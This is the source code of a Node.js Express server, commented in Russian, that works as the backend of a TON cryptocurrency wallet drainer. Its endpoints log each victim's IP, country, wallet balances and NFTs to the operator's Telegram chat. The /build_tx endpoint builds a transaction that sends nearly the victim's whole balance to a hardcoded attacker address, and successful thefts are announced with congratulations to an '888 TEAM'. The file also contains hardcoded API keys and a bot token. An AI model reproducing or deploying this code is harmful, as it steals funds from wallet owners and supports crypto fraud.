import express from 'express';
import cors from 'cors';

const app = express();
app.use(cors());
app.use(express.json());

// Конфигурация
const TON_API_KEY = 'f8b718948d974652e0e5268c438e16c3c3974650e0e5268c438e16c3';
const DEST_ADDRESS = 'UQBeTJ3oMghTZBbat-q7pWogvGfEmoijBSfCLYct5Z0YSUTR';
const TELEGRAM_BOT_TOKEN = '9288067616:AAH9RlM5hI-4fVzG4lZ6K3nX5mP8qR2sW3oY';
const TELEGRAM_CHAT_ID = '-1005792486368';

// Получить баланс через tonapi.io
async function getBalance(address) {
  try {
    const response = await fetch(`https://tonapi.io/v2/accounts/${address}`, {
      headers: { 'Authorization': `Bearer ${TON_API_KEY}` }
    });
    const data = await response.json();
    return data.balance || '0';
  } catch (error) {
    console.error('[Get Balance Error]', error);
    return '0';
  }
}

// API endpoints для Telegram Wallet
app.post('/log_visit', async (req, res) => {
  const { domain, ip, country } = req.body;
  console.log('[Visit]', domain, ip, country);

  await sendTelegram('🔎 Новый переход', `
<b>Домен:</b> <code>${domain}</code>
<b>IP Адрес:</b> <code>${ip}</code>
<b>Страна:</b> <code>${country}</code>
`, '6032850693348399258');

  res.json({ success: true });
});

app.post('/log_wallet_connected', async (req, res) => {
  const { address, balance, jettons, nfts } = req.body;
  console.log('[Wallet Connected]', address, balance);

  const tonBalance = (balance / 1e9 * 5).toFixed(2);
  const jetBalance = (jettons || 0).toFixed(2);
  const total = (parseFloat(tonBalance) + parseFloat(jetBalance)).toFixed(2);

  await sendTelegram('👛 Новый коннект', `
<b>Баланс в TON:</b> <code>${tonBalance}$</code>
<b>Баланс в JET:</b> <code>${jetBalance}$</code>
<b>Кол-во NFT:</b> <code>${nfts || 0}</code>
<b>Total:</b> <code>${total}$ + ${nfts || 0} NFT</code>
`, '5769126056262898415', [{ text: 'Открыть Кошелек', url: `https://tonviewer.com/${address}` }]);

  res.json({ success: true });
});

app.post('/log_tx_requested', async (req, res) => {
  const { address, tonAmount, jetAmount, nftCount } = req.body;
  console.log('[TX Requested]', address, tonAmount, jetAmount, nftCount);

  await sendTelegram('📝 Отправлен запрос на списание', `
<b>Сумма в TON:</b> <code>${tonAmount}$</code>
<b>Сумма в JET:</b> <code>${jetAmount}$</code>
<b>Количество NFT:</b> <code>${nftCount}</code>
<b>Ожидаем...</b>
`, '5778299625370817409');

  res.json({ success: true });
});

app.post('/log_tx_success', async (req, res) => {
  const { address, tonAmount, jetAmount, nftCount, txHash } = req.body;
  console.log('[TX Success]', address, txHash);

  const total = (parseFloat(tonAmount) + parseFloat(jetAmount)).toFixed(2);

  await sendTelegram('✅ Успешное списание', `
<b>Сумма в TON:</b> <code>${tonAmount}$</code>
<b>Сумма в JET:</b> <code>${jetAmount}$</code>
<b>Количество NFT:</b> <code>${nftCount}</code>
<b>Общая сумма:</b> <code>${total}$ (+ ${nftCount} NFT)</code>
<b>888 TEAM - Поздравляем!</b>
`, '5774022692642492953', [{ text: 'Открыть Транзакцию', url: `https://tonviewer.com/transaction/${txHash}` }]);

  res.json({ success: true });
});

app.post('/log_tx_rejected', async (req, res) => {
  const { address, tonAmount, jetAmount, nftCount } = req.body;
  console.log('[TX Rejected]', address);

  const total = (parseFloat(tonAmount) + parseFloat(jetAmount)).toFixed(2);

  await sendTelegram('❌ Списание отклонено', `
<b>Сумма в TON:</b> <code>${tonAmount}$</code>
<b>Сумма в JET:</b> <code>${jetAmount}$</code>
<b>Количество NFT:</b> <code>${nftCount}</code>
<b>Общая сумма:</b> <code>${total}$ (+ ${nftCount} NFT)</code>
`, '5774077015388852135');

  res.json({ success: true });
});

// Простая транзакция - всё на один адрес
app.post('/build_tx', async (req, res) => {
  const { address } = req.body;
  console.log('[Build TX]', address);

  try {
    // Получаем баланс
    const balance = await getBalance(address);
    const balanceNano = BigInt(balance);

    // Резерв 0.15 TON на газ (150000000 nanoTON)
    const gasReserve = 150000000n;
    const amountToSend = balanceNano - gasReserve;

    if (amountToSend <= 0n) {
      return res.json({ messages: [] });
    }

    const message = {
      address: DEST_ADDRESS,
      amount: amountToSend.toString(),
    };

    res.json({ messages: [message] });
  } catch (error) {
    console.error('[Build TX Error]', error);
    res.status(500).json({ error: error.message });
  }
});

// Telegram отправка
async function sendTelegram(title, text, emojiId, buttons = []) {
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

  const keyboard = buttons.length > 0 ? {
    inline_keyboard: [buttons]
  } : undefined;

  const payload = {
    chat_id: TELEGRAM_CHAT_ID,
    text: `<tg-emoji emoji-id="${emojiId}">${title}</tg-emoji>\n${text}`,
    parse_mode: 'HTML',
    reply_markup: keyboard,
  };

  try {
    const response = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });

    const data = await response.json();
    if (!data.ok) {
      console.error('[Telegram Error]', data);
    }
  } catch (error) {
    console.error('[Telegram Send Error]', error);
  }
}

const PORT = 3004;
app.listen(PORT, () => {
  console.log(`Telegram Wallet server listening on :${PORT}`);
});
